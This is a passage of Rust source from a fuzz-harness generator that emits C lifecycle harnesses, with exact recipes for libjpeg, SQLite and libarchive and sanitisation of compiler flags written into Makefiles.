    let SplitCompileContext {
        compile_flags,
        link_flags,
        c_compiler,
        c_compiler_family,
        build_context_provenance,
        build_context_dropped,
    } = split_c_compile_context(&args.compile_flags);
    let expert_jpeg_decompress = is_exact_libjpeg_header_reader(args);
    let expert_sqlite_prepare = is_exact_sqlite_prepare(args);
    if expert_jpeg_decompress || expert_sqlite_prepare {
        let mut target_includes = if expert_jpeg_decompress {
            // The target implementation includes private controller headers such
            // as jdmaster.h whose structs are intentionally incomplete outside
            // their owning translation units. An expert harness uses only the
            // stable public API, and carrying those private headers forward can
            // make even that public harness ill-formed.
            Vec::new()
        } else {
            args.target_includes.clone()
        };
        // Auto mode can identify the exact public symbol before its dependency
        // closure has promoted jpeglib.h to a direct include.  The fixed recipe
        // uses only that public API, so make the required public header explicit
        // instead of falling back to synthesizing libjpeg's private controller
        // structs from the implementation translation unit.
        if expert_jpeg_decompress
            && !target_includes.iter().any(|header| {
                Path::new(header)
                    .file_name()
                    .is_some_and(|name| name == "jpeglib.h")
            })
        {
            target_includes.push("jpeglib.h".to_owned());
        }
        return Ok(CSequenceTemplateContext {
            arg_layout: crate::arg_layout::ArgLayout::new("c", "sequence", Vec::new()),
            harness_id: args.harness_id.clone(),
            target_includes: target_include::target_includes(
                C_DRIVER,
                &target_includes,
                &args.source_path,
                &args.target_includes_dirs,
            )?,
            target_includes_dirs: recipe_paths(&args.target_includes_dirs),
            target_sources: recipe_paths(&args.target_sources),
            compile_flags,
            link_flags: link_flags.clone(),
            build_context_provenance,
            build_context_dropped,
            c_compiler,
            c_compiler_family,
            c_runtime_include: crate::build_safety::recipe_path(&crate::build_safety::make_path(
                &args.c_runtime_include,
            )),
            emit_forward_declaration: false,
            forward_tags: Vec::new(),
            expert_jpeg_decompress,
            expert_sqlite_prepare,
            handle_type: String::new(),
            handle_param_type: String::new(),
            handle_value_type: String::new(),
            init_returns_handle: false,
            init_out_handle: false,
            handle_is_pointer_value: false,
            init_step: None,
            guard_op_loop_on_init: false,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            op_steps: Vec::new(),
            op_step_max: 0,
            op_max_steps: 0,
            op_ctrl_len: 0,
            thread_slots: Vec::new(),
            derives_handle: false,
            configure_steps: Vec::new(),
            mined_protocol_steps: Vec::new(),
            mined_protocol_allows_random: false,
            mined_protocol_declarations: Vec::new(),
            mined_protocol_objects: Vec::new(),
            protocol_portfolio_lanes: 1,
            callback_actions: Vec::new(),
            expert_stream_pump: None,
            expert_output_drain: None,
            end_step: None,
        });
    }
    if args.op_steps.is_empty() {
        return Err(HarnessGenError::UnsupportedParamType(
            "C sequence harness requires at least one lifecycle operation".to_owned(),
        ));
    }
    let registry = TypeRegistry::from_defs(args.type_defs.iter());
    // An in-place sequence stack-allocates `{handle_type} _bhf_handle;` and drives
    // the lifecycle through `&_bhf_handle`, which REQUIRES a complete handle type.
    // A returning lifecycle stores the constructor's opaque pointer value instead
    // and deliberately does not require the pointee definition. When the in-place
    // handle's struct is merely forward-declared in the harness's headers — its body
    // lives only in a non-included `.c`, e.g. tidwall/hashmap.c's `struct hashmap`
    // (`hashmap_new` needs caller-supplied hash/compare function pointers, so it is
    // unconstructible) — that declaration is an illegal "variable has incomplete
    // type". The registry resolves such a handle to `Opaque`; SKIP cleanly instead
    // of emitting an un-compilable harness that fails the build.
    let handle_is_pointer_value =
        args.init_returns_handle || args.init_out_handle_argument.is_some();
    if !handle_is_pointer_value
        && matches!(registry.resolve(&args.handle_type), TypeShape::Opaque(_))
    {
        return Err(HarnessGenError::UnsupportedParamType(format!(
            "C sequence handle '{}' is incomplete in the harness's included headers \
             (its full definition is visible only in a non-included source); cannot \
             stack-allocate it — skipping",
            args.handle_type
        )));
    }
    let handle_field_initializers = if handle_is_pointer_value {
        Vec::new()
    } else {
        let declared_fields = match registry.resolve(&args.handle_type) {
            TypeShape::Struct { fields, .. } | TypeShape::Union { fields, .. } => fields,
            _ => Vec::new(),
        };
        args.handle_field_initializers
            .iter()
            .filter(|initializer| {
                safe_c_protocol_constant(&initializer.value)
                    && declared_fields.iter().any(|field| {
                        field.name == initializer.field
                            && matches!(
                                &field.shape,
                                TypeShape::Scalar(_)
                                    | TypeShape::Enum { .. }
                                    | TypeShape::Pointer(_)
                            )
                    })
            })
            .cloned()
            .collect()
    };
    let mut init_step = args
        .init_step
        .as_ref()
        .map(|step| {
            if args.init_returns_handle {
                build_c_returning_init_emission(
                    step,
                    "_bhf_init_result",
                    &registry,
                    args.decoder_limits,
                )
            } else if let Some(output_argument) = args.init_out_handle_argument {
                build_c_out_handle_init_emission(step, output_argument, "_bhf_init_result")
            } else {
                build_c_sequence_step_emission(
                    step,
                    "_bhf_init",
                    "_bhf_init_result",
                    &registry,
                    args.decoder_limits,
                    true,
                )
            }
        })
        .transpose()?;
    if handle_is_pointer_value && init_step.is_none() {
        return Err(HarnessGenError::UnsupportedParamType(
            "C returning-handle sequence requires a constructor".to_owned(),
        ));
    }
    // The selected target is the baseline operation and must occupy slot zero.
    // Short bootstrap seeds do not yet contain the 41-byte control block; the
    // template deliberately executes slot zero once for them so every campaign
    // reaches the requested endpoint before structure-aware mutation grows a
    // full sequence program.
    // Configuration is emitted once from stable storage below and is not also a
    // selectable op. Repeating a setter with a case-local allocated user-data
    // pointer would leave the library holding freed memory after the case exits;
    // it also wastes scarce sequence slots on setup an expert performs once.
    let mut ordered_op_specs = args
        .op_steps
        .iter()
        .filter(|step| step.role != CStepRole::Configure)
        .cloned()
        .collect::<Vec<_>>();
    if let Some(index) = ordered_op_specs
        .iter()
        .position(|step| step.name == args.target.name)
    {
        let target_step = ordered_op_specs.remove(index);
        ordered_op_specs.insert(0, target_step);
    }
    let mut op_steps = Vec::new();
    for (index, step) in ordered_op_specs.iter().enumerate() {
        match build_c_sequence_step_emission(
            step,
            &format!("_bhf_step{index}"),
            &format!("_bhf_step{index}_result"),
            &registry,
            args.decoder_limits,
            step.role == CStepRole::Open,
        ) {
            Ok(emission) => op_steps.push(emission),
            Err(error) if index > 0 => {
                eprintln!(
                    "warning: skipping C lifecycle operation '{}' with unsupported parameters: {error}",
                    step.name
                );
            }
            Err(error) => return Err(error),
        }
    }
    if op_steps.is_empty() {
        return Err(HarnessGenError::UnsupportedParamType(
            "C sequence harness requires at least one decodable lifecycle operation".to_owned(),
        ));
    }
    let mut end_step = args
        .end_step
        .as_ref()
        .map(|step| {
            build_c_sequence_step_emission(
                step,
                "_bhf_end",
                "_bhf_end_result",
                &registry,
                args.decoder_limits,
                false,
            )
        })
        .transpose()?;

    // Result threading. An op's RETURN value can be the argument a later op
    // needs — `id = add(x); remove(id); get(id)`, `p = alloc(); use(p)`. Without
    // it every argument is decoded fresh from the input and no value produced by
    // the sequence is ever consumed by it, which puts the whole handle/id
    // threading bug class out of reach by construction.
    let thread_slots = thread_slots_for(&op_steps, &ordered_op_specs);
    apply_result_threading(&mut op_steps, &ordered_op_specs, &thread_slots);

    if handle_is_pointer_value {
        for step in &mut op_steps {
            step.receiver = "_bhf_handle".to_owned();
        }
    }

    // Derived objects. An op can take the live handle and return a NEW one
    // derived from it — libexpat's
    // `XML_ExternalEntityParserCreate(parentParser, ...)` builds a child parser
    // from a still-live parent, and driving that child is worth more measured
    // coverage on expat than any other single technique. Without it the harness
    // only ever drives the one object it constructed, and the entire subsystem
    // reachable through a derived object is unreachable.
    let handle_value_type = if handle_is_pointer_value {
        emit_c_type(&args.handle_type)
    } else {
        format!("{} *", emit_c_type(&args.handle_type))
    };
    let mut derives_handle =
        mark_derived_handle_producers(&mut op_steps, &handle_value_type, handle_is_pointer_value);

    // Configuration runs ONCE, unconditionally, between construction and use —
    // the step every expert harness performs and a fuzzed op program only
    // performs by luck. Emitted with its own variable prefix so it can coexist
    // with the same op still being selectable inside the loop.
    let mut configure_steps = Vec::new();
    let exact_libarchive_reader = is_exact_libarchive_reader_open(&args.target.name);
    for (index, step) in args
        .op_steps
        .iter()
        .filter(|step| {
            if step.role != CStepRole::Configure {
                return false;
            }
            // The fixed reader pump mirrors libarchive's maintained fuzz
            // harness. Once every filter and format is enabled, an unrelated
            // value-taking setter (notably archive_read_set_format with a
            // random `int`) can only narrow/disable that surface or fail. Keep
            // the two proven aggregate setup calls and omit speculative setup
            // from this exact protocol.
            !exact_libarchive_reader
                || matches!(
                    step.name.as_str(),
                    "archive_read_support_filter_all" | "archive_read_support_format_all"
                )
        })
        .enumerate()
    {
        if let Ok(mut emission) = build_c_sequence_step_emission(
            step,
            &format!("_bhf_cfg{index}"),
            &format!("_bhf_cfg{index}_result"),
            &registry,
            args.decoder_limits,
            false,
        ) {
            if handle_is_pointer_value {
                emission.receiver = "_bhf_handle".to_owned();
            }
            if args.receiver_configuration_names.contains(&step.name) {
                if let Some(context_index) = step.params.iter().position(|param| {
                    let c_type = emit_c_type(&param.c_type);
                    c_type.trim().ends_with('*') && !c_type.contains("(*")
                }) {
                    let param = &mut emission.params[context_index];
                    param.support = None;
                    param.decl.clear();
                    param.arg = emission.receiver.clone();
                    param.free = None;
                    emission.callback_context_arg = Some(context_index);
                }
            }
            configure_steps.push(emission);
        }
    }

    // Reproduce high-confidence call protocols mined from maintained project
    // fuzzers/tests. Unlike the random op program this keeps repetitions and
    // stable flags (`parse(..., 0)` then `parse(..., 1)`) intact. Every call was
    // already declaration/type checked by the CLI; codegen independently
    // validates argument counts and literal syntax before emitting it.
    let mut mined_protocol_steps = Vec::new();
    let mut protocol_supported = true;
    for (index, observed) in args.protocol_steps.iter().enumerate() {
        match build_c_protocol_step_emission(
            observed,
            &format!("_bhf_protocol{index}"),
            &format!("_bhf_protocol{index}_result"),
            &registry,
            args.decoder_limits,
            if handle_is_pointer_value {
                "_bhf_handle"
            } else {
                "&_bhf_handle"
            },
            &mined_protocol_steps,
        ) {
            Ok(emission) => mined_protocol_steps.push(emission),
            Err(error) => {
                eprintln!(
                    "warning: ignoring mined C protocol because '{}' cannot be emitted safely: {error}",
                    observed.step.name
                );
                protocol_supported = false;
                break;
            }
        }
    }
    if !protocol_supported
        || mined_protocol_steps.len() < 2
        || !mined_protocol_steps.iter().any(|step| step.marks_target)
    {
        mined_protocol_steps.clear();
    }
    let mined_protocol_allows_random = mined_protocol_steps.last().is_some_and(|step| {
        let lower = step.name.to_ascii_lowercase();
        lower.contains("reset") || lower.contains("reinit") || lower.contains("reinitialize")
    });
    let mut mined_protocol_declarations = Vec::new();
    for step in &mined_protocol_steps {
        if !mined_protocol_declarations
            .iter()
            .any(|decl: &CSequenceStepEmission| decl.name == step.name)
        {
            mined_protocol_declarations.push(step.clone());
        }
    }
    let mut mined_protocol_objects = Vec::new();
    if !mined_protocol_steps.is_empty() && end_step.is_some() {
        for (object_index, object) in args.protocol_objects.iter().enumerate() {
            let built = (|| -> Result<CProtocolObjectEmission, HarnessGenError> {
                if object.constructor.params.len() != object.args.len() {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined constructor '{}' has {} argument recipes for {} parameters",
                        object.constructor.name,
                        object.args.len(),
                        object.constructor.params.len()
                    )));
                }
                let handle_name = format!("_bhf_protocol_object{object_index}");
                let decoder_constructor =
                    decoder_safe_protocol_step(&object.constructor, &object.args);
                let mut constructor = build_c_sequence_step_emission(
                    &decoder_constructor,
                    &format!("_bhf_object{object_index}_ctor"),
                    &handle_name,
                    &registry,
                    args.decoder_limits,
                    false,
                )?;
                if canonical_c_type(&constructor.return_type)
                    != canonical_c_type(&handle_value_type)
                {
                    return Err(HarnessGenError::UnsupportedParamType(format!(
                        "mined constructor '{}' returns '{}' rather than handle type '{}'",
                        object.constructor.name, constructor.return_type, handle_value_type
                    )));
                }
                constructor.receiver = if object.uses_primary_as_parent {
                    "_bhf_handle".to_owned()
                } else {
                    String::new()
                };
                apply_c_protocol_args(
                    &mut constructor,
                    &object.constructor.params,
                    &object.args,
                    "_bhf_handle",
                    &[],
                )?;

                let mut object_protocol = Vec::new();
                for (step_index, observed) in args.protocol_steps.iter().enumerate() {
                    let emission = build_c_protocol_step_emission(
                        observed,
                        &format!("_bhf_object{object_index}_protocol{step_index}"),
                        &format!("_bhf_object{object_index}_protocol{step_index}_result"),
                        &registry,
                        args.decoder_limits,
                        &handle_name,
                        &object_protocol,
                    )?;
                    object_protocol.push(emission);
                }
                let mut object_end = end_step.clone();
                if let Some(step) = &mut object_end {
                    step.receiver = handle_name.clone();
                    step.receiver_selector = None;
                }
                Ok(CProtocolObjectEmission {
                    handle_name,
                    constructor,
                    constructor_uses_parent: object.uses_primary_as_parent,
                    protocol_steps: object_protocol,
                    end_step: object_end,
                })
            })();
            match built {
                Ok(object) => mined_protocol_objects.push(object),
                Err(error) => eprintln!(
                    "warning: skipping mined protocol object '{}': {error}",
                    object.constructor.name
                ),
            }
        }
    }

    if args.target_declared_in_header {
        if let Some(step) = &mut init_step {
            strip_sequence_callback_typedefs(step);
        }
        for step in &mut op_steps {
            strip_sequence_callback_typedefs(step);
        }
        for step in &mut configure_steps {
            strip_sequence_callback_typedefs(step);
        }
        for step in &mut mined_protocol_steps {
            strip_sequence_callback_typedefs(step);
        }
        for step in &mut mined_protocol_declarations {
            strip_sequence_callback_typedefs(step);
        }
        for object in &mut mined_protocol_objects {
            strip_sequence_callback_typedefs(&mut object.constructor);
            for step in &mut object.protocol_steps {
                strip_sequence_callback_typedefs(step);
            }
            if let Some(step) = &mut object.end_step {
                strip_sequence_callback_typedefs(step);
            }
        }
        if let Some(step) = &mut end_step {
            strip_sequence_callback_typedefs(step);
        }
    }

    let mut callback_action_bound = false;
    if let Some(action) = &args.callback_action {
        if let Some(step) = &mut init_step {
            disable_sequence_callback_actions(step);
        }
        for step in &mut op_steps {
            disable_sequence_callback_actions(step);
        }
        for step in &mut mined_protocol_steps {
            disable_sequence_callback_actions(step);
        }
        for object in &mut mined_protocol_objects {
            disable_sequence_callback_actions(&mut object.constructor);
            for step in &mut object.protocol_steps {
                disable_sequence_callback_actions(step);
            }
            if let Some(step) = &mut object.end_step {
                disable_sequence_callback_actions(step);
            }
        }
        if let Some(step) = &mut end_step {
            disable_sequence_callback_actions(step);
        }
        for step in &mut configure_steps {
            for (index, param) in step.params.iter_mut().enumerate() {
                let active =
                    step.name == action.configuration_name && index == action.configuration_arg;
                callback_action_bound |= set_sequence_callback_action(param, active);
            }
        }
    }

    let expert_stream_pump = libarchive_expert_stream_pump(args, &op_steps);
    let expert_output_drain = expert_stream_pump
        .is_none()
        .then(|| output_drain_pump(args, &op_steps, &registry))
        .flatten();
    if expert_stream_pump.is_some() || expert_output_drain.is_some() {
        // The bounded libarchive pump models nested header/data loops, which a
        // flat observed trace cannot express. Keep the structurally richer
        // recipe when both sources provide evidence.
        mined_protocol_steps.clear();
        mined_protocol_declarations.clear();
        mined_protocol_objects.clear();
    }
    if !mined_protocol_steps.is_empty() && !mined_protocol_allows_random {
        // The mined branch replaces the random op program, so none of that
        // program's derived-handle producers execute. Do not emit a teardown
        // for an undeclared/nonexistent derived slot.
        derives_handle = false;
    }

    let callback_actions = callback_action_bound
        .then_some(args.callback_action.as_ref())
        .flatten()
        .map(|action| {
            std::iter::once(&action.step)
                .chain(&action.alternative_steps)
                .filter_map(|step| {
                    let mut action_args = Vec::new();
                    for (index, param) in step.params.iter().enumerate() {
                        if !matches!(
                            registry.resolve(&param.c_type),
                            TypeShape::Scalar(_) | TypeShape::Enum { .. }
                        ) {
                            eprintln!(
                    "warning: callback action '{}' ignored because parameter '{}' is not scalar",
                    step.name, param.name
                );
                            return None;
                        }
                        let c_type = emit_c_type(&param.c_type);
                        action_args.push(format!(
                            "({c_type})((_bhf_callback_choice >> {}) & 1u)",
                            index % 8
                        ));
                    }
                    Some(CCallbackActionEmission {
                        name: step.name.clone(),
                        handle_param_type: emit_c_type(&args.handle_param_type),
                        args: action_args,
                    })
                })
                .collect::<Vec<_>>()
        })
        .unwrap_or_default();

    let protocol_portfolio_lanes = if expert_stream_pump
        .as_ref()
        .is_some_and(|pump| pump.skip_step.is_some())
    {
        2
    } else if mined_protocol_objects.is_empty() {
        1
    } else {
        mined_protocol_objects.len() + 1
    };
    let op_ctrl_len = 1 + MAX_SEQUENCE_STEPS * 5 + usize::from(protocol_portfolio_lanes > 1);

    let mut context = CSequenceTemplateContext {
        arg_layout: crate::arg_layout::ArgLayout::new("c", "sequence", Vec::new()),
        harness_id: args.harness_id.clone(),
        target_includes: target_include::target_includes(
            C_DRIVER,
            &args.target_includes,
            &args.source_path,
            &args.target_includes_dirs,
        )?,
        target_includes_dirs: recipe_paths(&args.target_includes_dirs),
        target_sources: recipe_paths(&args.target_sources),
        compile_flags,
        link_flags,
        build_context_provenance,
        build_context_dropped,
        c_compiler,
        c_compiler_family,
        c_runtime_include: crate::build_safety::recipe_path(&crate::build_safety::make_path(
            &args.c_runtime_include,
        )),
        emit_forward_declaration: !args.target_declared_in_header,
        forward_tags: Vec::new(),
        expert_jpeg_decompress: false,
        expert_sqlite_prepare: false,
        handle_type: emit_c_type(&args.handle_type),
        handle_param_type: emit_c_type(&args.handle_param_type),
        handle_value_type,
        init_returns_handle: args.init_returns_handle,
        init_out_handle: args.init_out_handle_argument.is_some(),
        handle_is_pointer_value,
        guard_op_loop_on_init: init_step.as_ref().is_some_and(|s| s.is_status_return),
        init_success_nonzero: args.init_success_nonzero,
        handle_field_initializers,
        init_step,
        op_step_max: op_steps.len().saturating_sub(1),
        op_max_steps: MAX_SEQUENCE_STEPS,
        op_ctrl_len,
        thread_slots,
        derives_handle,
        configure_steps,
        mined_protocol_steps,
        mined_protocol_allows_random,
        mined_protocol_declarations,
        mined_protocol_objects,
        protocol_portfolio_lanes,
        callback_actions,
        expert_stream_pump,
        expert_output_drain,
        op_steps,
        end_step,
    };
    context.forward_tags = context.prototype_tags();
    Ok(context)
}

impl CSequenceTemplateContext {
    /// The `struct`/`union` tags the lifecycle prototypes the template emits
    /// name (the handle, every step's return and parameter types, an output
    /// drain's cleanup parameter).
    fn prototype_tags(&self) -> Vec<String> {
        let steps = self
            .init_step
            .iter()
            .chain(&self.op_steps)
            .chain(&self.mined_protocol_declarations)
            .chain(&self.end_step);
        let mut types = vec![self.handle_param_type.as_str()];
        for step in steps {
            types.push(step.return_type.as_str());
            types.extend(step.params.iter().map(|param| param.c_type.as_str()));
        }
        if let Some(drain) = &self.expert_output_drain {
            types.push(drain.cleanup_param_type.as_str());
        }
        tag_declarations(types)
    }
}

/// The `struct` and `union` tags `types` name, as file-scope declarations
/// (`struct widget_ctx`), each once, in the order first named.
///
/// A harness declares a target no header declares with its own prototype. A
/// tag first named inside that prototype's parameter list is declared in the
/// prototype's scope alone, a type distinct from the same tag the harness body
/// names, so the call passes an incompatible pointer, which newer compilers
/// reject. Declared at file scope first, both name one type; a tag a header
/// already declared or defined is merely redeclared. (An `enum` cannot be
/// declared without its enumerators in C, and is left out.)
fn tag_declarations<'a>(types: impl IntoIterator<Item = &'a str>) -> Vec<String> {
    let mut tags: Vec<String> = Vec::new();
    for ty in types {
        let words: Vec<&str> = ty
            .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
            .filter(|word| !word.is_empty())
            .collect();
        for pair in words.windows(2) {
            let (keyword, name) = (pair[0], pair[1]);
            if matches!(keyword, "struct" | "union")
                && name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                && !matches!(name, "const" | "volatile" | "restrict")
            {
                let tag = format!("{keyword} {name}");
                if !tags.contains(&tag) {
                    tags.push(tag);
                }
            }
        }
    }
    tags
}

/// A deliberately narrow gate for the public libjpeg decompressor state
/// machine. The globally canonical target name and exact public arity prevent
/// this fixed protocol from being applied to an unrelated function.  Header
/// discovery is deliberately not part of this gate because auto mode may select
/// the recipe before promoting transitive includes; the context adds jpeglib.h
/// explicitly. `target_declared_in_header` is also deliberately not required:
/// jpeglib.h spells the declaration as `EXTERN(int)`, which conservative source
/// parsing may not recognize even though that exact included header declares it.
fn is_exact_libjpeg_header_reader(args: &GenerateCSequenceArgs) -> bool {
    args.target.name == "jpeg_read_header" && args.target.params.len() == 2
}

/// Exact gate for SQLite's public compile/execute lifecycle. As with the
/// libjpeg recipe, this is declaration/header shaped rather than a loose name
/// heuristic, because substituting SQL VM operations into another handle API
/// would be unsound.
fn is_exact_sqlite_prepare(args: &GenerateCSequenceArgs) -> bool {
    if args.target.name != "sqlite3_prepare_v2"
        || args.target.params.len() != 5
        || !args.target_includes.iter().any(|header| {
            Path::new(header).file_name().is_some_and(|name| {
                // SQLite's canonical source-tree definition is reached through
                // sqliteInt.h, while installed/amalgamation consumers see the
                // same public declaration in sqlite3.h.
                name == "sqlite3.h" || name == "sqliteInt.h"
            })
        })
    {
        return false;
    }
    true
}

/// Build a bounded, evidence-backed pull-parser loop. The CLI has already
/// matched the target/cleanup declarations against one maintained loop;
/// codegen independently verifies that the output pointee is a complete
/// aggregate with the observed terminal field before replacing the generic
/// fuzz decoder with stable caller-owned storage.
fn output_drain_pump(
    args: &GenerateCSequenceArgs,
    op_steps: &[CSequenceStepEmission],
    registry: &TypeRegistry,
) -> Option<CExpertOutputDrain> {
    let protocol = args.output_drain_protocol.as_ref()?;
    if !safe_c_protocol_constant(&protocol.terminal_value)
        || protocol
            .terminal_field
            .chars()
            .next()
            .is_none_or(|ch| !(ch.is_ascii_alphabetic() || ch == '_'))
        || !protocol
            .terminal_field
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
    {
        return None;
    }
    let declared = args
        .op_steps
        .iter()
        .find(|step| step.name == args.target.name)?;
    let output_param = declared.params.get(protocol.output_argument)?;
    if canonical_c_type(&output_param.c_type) != canonical_c_type(&protocol.cleanup_param_type)
        || output_param
            .c_type
            .split_whitespace()
            .any(|token| token == "const")
    {
        return None;
    }
    let pointer_type = emit_c_type(&output_param.c_type);
    let pointee = pointer_base(&pointer_type)?;
    let fields = match registry.resolve(pointee) {
        TypeShape::Struct { fields, .. } | TypeShape::Union { fields, .. } => fields,
        _ => return None,
    };
    if !fields.iter().any(|field| {
        field.name == protocol.terminal_field
            && matches!(field.shape, TypeShape::Scalar(_) | TypeShape::Enum { .. })
    }) {
        return None;
    }

    let mut target_step = op_steps
        .iter()
        .find(|step| step.name == args.target.name)?
        .clone();
    if !target_step.return_type_present || protocol.output_argument >= target_step.params.len() {
        return None;
    }
    let output_value = "_bhf_drain_output".to_owned();
    let output_pointer = "_bhf_drain_output_ptr".to_owned();
    target_step.params[protocol.output_argument] = CParamEmission {
        support: None,
        decl: format!(
            "{pointee} {output_value}; memset(&{output_value}, 0, sizeof({output_value})); {pointer_type} {output_pointer} = &{output_value}"
        ),
        arg: output_pointer.clone(),
        c_type: pointer_type,
        free: None,
    };
    target_step.receiver = if args.init_returns_handle || args.init_out_handle_argument.is_some() {
        "_bhf_handle".to_owned()
    } else {
        "&_bhf_handle".to_owned()
    };
    target_step.receiver_selector = None;

    Some(CExpertOutputDrain {
        target_step,
        output_value,
        output_pointer,
        cleanup_name: protocol.cleanup_name.clone(),
        cleanup_param_type: emit_c_type(&protocol.cleanup_param_type),
        terminal_field: protocol.terminal_field.clone(),
        terminal_value: protocol.terminal_value.clone(),
        success_nonzero: protocol.success_nonzero,
        iteration_cap: 256,
    })
}

/// Recognise the public libarchive reader protocol whose call dependencies are
/// strong enough to drive without guessing:
///
/// `archive_read_open_memory` -> (`archive_read_next_header` ->
/// `archive_read_data`*)*.
///
/// This is deliberately exact rather than a broad name heuristic. Applying a
/// nested drain loop to an arbitrary `next`/`read` API could violate a library's
/// state contract and manufacture crashes. These libarchive functions have a
/// documented protocol and are also the sequence used by its maintained
/// OSS-Fuzz harness. Caps keep corrupt, highly-compressed inputs from spending
/// an unbounded amount of time in one testcase.
fn libarchive_expert_stream_pump(
    args: &GenerateCSequenceArgs,
    op_steps: &[CSequenceStepEmission],
) -> Option<CExpertStreamPump> {
    if !is_exact_libarchive_reader_open(&args.target.name) {
        return None;
    }
    let mut open_step = op_steps
        .iter()
        .find(|step| step.name == args.target.name)?
        .clone();
    let mut header_step = op_steps
        .iter()
        .find(|step| step.name == "archive_read_next_header")?
        .clone();
    let mut data_step = op_steps
        .iter()
        .find(|step| step.name == "archive_read_data")?
        .clone();
    let mut skip_step = op_steps
        .iter()
        .find(|step| {
            step.name == "archive_read_data_skip"
                && step.return_type_present
                && step.params.is_empty()
        })
        .cloned();
    if !(open_step.return_type_present
        && header_step.return_type_present
        && data_step.return_type_present)
    {
        return None;
    }
    // `archive_read_data` has the exact public `(archive *, void *, size_t)`
    // signature. Use one small scratch buffer for the whole drain, matching the
    // maintained expert harness. The generic output-pair decoder would allocate
    // and free a ~64 KiB heap block on every read call—up to 4096 times per
    // entry—which burns fuzzing throughput without adding input entropy.
    if data_step.params.len() != 2
        || canonical_c_type(&data_step.params[0].c_type) != "void *"
        || !is_length_param(&data_step.params[1].c_type)
    {
        return None;
    }

    // The pump always owns/drives the primary reader. Receiver selection is a
    // sequence-program feature and has no place in this fixed protocol.
    for step in [&mut open_step, &mut header_step, &mut data_step] {
        step.receiver = if args.init_returns_handle || args.init_out_handle_argument.is_some() {
            "_bhf_handle".to_owned()
        } else {
            "&_bhf_handle".to_owned()
        };
        step.receiver_selector = None;
    }
    if let Some(step) = &mut skip_step {
        step.receiver = if args.init_returns_handle || args.init_out_handle_argument.is_some() {
            "_bhf_handle".to_owned()
        } else {
            "&_bhf_handle".to_owned()
        };
        step.receiver_selector = None;
    }

    Some(CExpertStreamPump {
        open_step,
        header_step,
        data_step,
        skip_step,
        data_buffer_name: "_bhf_archive_data_buffer".to_owned(),
        data_buffer_bytes: 4096,
        entry_cap: 256,
        data_cap: 4096,
    })
}

fn is_exact_libarchive_reader_open(name: &str) -> bool {
    matches!(
        name,
        "archive_read_open_memory"
            | "archive_read_open_memory2"
            | "archive_read_open_file"
            | "archive_read_open_filename"
            | "archive_read_open_filename_w"
            | "archive_read_open_filenames"
            | "archive_read_open_filenames_w"
    )
}

fn is_exact_libarchive_file_reader_open(name: &str) -> bool {
    matches!(
        name,
        "archive_read_open_file"
            | "archive_read_open_filename"
            | "archive_read_open_filename_w"
            | "archive_read_open_filenames"
            | "archive_read_open_filenames_w"
    )
}

fn strip_sequence_callback_typedefs(step: &mut CSequenceStepEmission) {
    step.params = std::mem::take(&mut step.params)
        .into_iter()
        .map(strip_redundant_callback_typedef)
        .collect();
}

fn set_sequence_callback_action(param: &mut CParamEmission, active: bool) -> bool {
    let Some(support) = param.support.as_mut() else {
        return false;
    };
    if !support.contains("BHF_CALLBACK_OBSERVE") {
        return false;
    }
    if !active {
        *support = support.replace("BHF_CALLBACK_OBSERVE", "BHF_CALLBACK_IGNORE");
    }
    active
}

fn disable_sequence_callback_actions(step: &mut CSequenceStepEmission) {
    for param in &mut step.params {
        set_sequence_callback_action(param, false);
    }
}

/// A C target's build-context flags, split into what the Makefile needs.
struct SplitCompileContext {
    compile_flags: Vec<String>,
    link_flags: Vec<String>,
    c_compiler: String,
    c_compiler_family: String,
    build_context_provenance: String,
    build_context_dropped: String,
}

fn split_c_compile_context(flags: &[String]) -> SplitCompileContext {
    let mut compiler = None;
    let mut provenance = "none".to_owned();
    let mut dropped = "none".to_owned();
    let mut link_flags = Vec::new();
    let compile_flags = flags
        .iter()
        .filter_map(|flag| {
            if let Some(value) = flag.strip_prefix(BUILD_CONTEXT_COMPILER_PREFIX) {
                // SECURITY: `compiler` becomes the Makefile's `CC`, which heads every
                // recipe line. It comes from the scanned tree's compile_commands.json.
                // Validation upstream only saw the PREFIXED pseudo-flag, where the
                // single-quote relaxation for compile flags makes a value carrying `;`
                // look acceptable; stripping the prefix removes that cover.
                compiler =
                    Some(value.to_owned()).filter(|v| crate::build_safety::is_compiler_token(v));
                None
            } else if let Some(value) = flag.strip_prefix(BUILD_CONTEXT_PROVENANCE_PREFIX) {
                provenance = value.to_owned();
                None
            } else if let Some(value) = flag.strip_prefix(BUILD_CONTEXT_DROPPED_PREFIX) {
                dropped = value.to_owned();
                None
            } else if let Some(value) = flag.strip_prefix(BUILD_CONTEXT_LDFLAG_PREFIX) {
                // A link input (an import library) for the link lines only.
                link_flags.push(crate::build_safety::recipe_token(value));
                None
            } else {
                // Single-quote a flag that needs it. A CMake version-comparison
                // define (`-DLLAMA_VERSIONS=>=3`) is legitimate but its `>` would
                // redirect if emitted bare into the recipe; `validate_*` has
                // already refused anything no quoting can make safe.
                Some(crate::build_safety::recipe_token(flag))
            }
        })
        .collect();
    let compiler = compiler.unwrap_or_else(|| "clang".to_owned());
    // Only the fallback for a Makefile that cannot ask the compiler itself; the
    // shared name normalisation keeps a cross-prefixed `aarch64-linux-gnu-gcc`
    // in the GCC family, as the compile-database reader already accepts it.
    let c_compiler_family = crate::compiler_family::family_from_name(&compiler)
        .unwrap_or(crate::compiler_family::CompilerFamily::Clang)
        .make_value()
        .to_owned();
    SplitCompileContext {
        compile_flags,
        link_flags,
        // `CC = <compiler>` heads every recipe; one under a spaced directory is
        // double-quoted so it stays a single word.
        c_compiler: crate::build_safety::recipe_path(&crate::build_safety::make_path(Path::new(
            &compiler,
        ))),
        c_compiler_family,
        // Metadata lands in `NAME = <value>` assignments; a newline would end the
        // assignment and let the remainder parse as Makefile source.
        build_context_provenance: crate::build_safety::make_metadata_value(&provenance),
        build_context_dropped: crate::build_safety::make_metadata_value(&dropped),
    }
}

/// Mark ops that return a NEW handle derived from the live one, and give every
/// op a receiver expression that can select the derived object.
///
/// libexpat's `XML_ExternalEntityParserCreate(parentParser, ...)` is the shape:
/// a child built from a still-live parent, whose own subsystem is reachable no
/// other way. Measured on expat, driving derived parsers was worth +594 library
/// lines — more than any other single technique in the ablation.
///
/// The receiver is chosen per call from one input byte and only while a derived
/// object exists, so an unproductive prefix behaves exactly as before.
